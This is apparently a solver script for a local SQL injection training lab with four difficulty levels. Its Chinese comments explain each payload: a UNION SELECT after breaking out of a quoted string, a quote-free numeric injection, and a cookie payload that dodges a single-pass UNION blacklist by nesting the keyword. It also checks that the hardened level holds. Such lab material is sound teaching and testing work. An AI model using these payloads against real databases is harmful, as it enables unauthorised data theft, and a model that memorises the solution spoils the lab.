#!/usr/bin/env python3
"""解題側：三個等級各用一種 payload，並確認 impossible 打不動。用法：solve.py http://127.0.0.1:8006"""
import re, sys, urllib.parse, urllib.request

base = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8006").rstrip("/")

def get(level, id_=None, cookie=None):
    q = {"level": level} | ({"id": id_} if id_ is not None else {})
    req = urllib.request.Request(f"{base}/?{urllib.parse.urlencode(q)}")
    if cookie is not None:
        req.add_header("Cookie", f"id={urllib.parse.quote(cookie)}")
    return urllib.request.urlopen(req, timeout=5).read().decode()

def flag_in(html):
    m = re.search(r"FORGE\{[^}]+\}", html)
    return m.group(0) if m else None

found = {
    # low：字串情境 → 先用 ' 跳出，再 UNION 接第二個查詢，-- 註解掉尾巴的 '
    "low": flag_in(get("low", "' UNION SELECT flag, 'x' FROM secrets-- ")),
    # medium：數字情境 → 整條 payload 不用任何引號（連補欄位都用數字 2），引號跳脫形同虛設
    "medium": flag_in(get("medium", "0 UNION SELECT flag, 2 FROM secrets")),
    # high：黑名單只拿掉一次大寫 UNION → 用小寫或 UNIUNIONON；-- 吃掉 LIMIT 1；id 不存在讓 flag 成為第一列
    "high": flag_in(get("high", cookie="nope' UNIUNIONON SELECT flag, 'x' FROM secrets-- ")),
}
imp = get("impossible", "0 UNION SELECT flag, 'x' FROM secrets")
assert flag_in(imp) is None and "numeric" in imp, "impossible 不該被打穿"
print(f"[solve] {found}", file=sys.stderr)
assert len(set(found.values())) == 1 and None not in found.values()
print(found["low"])
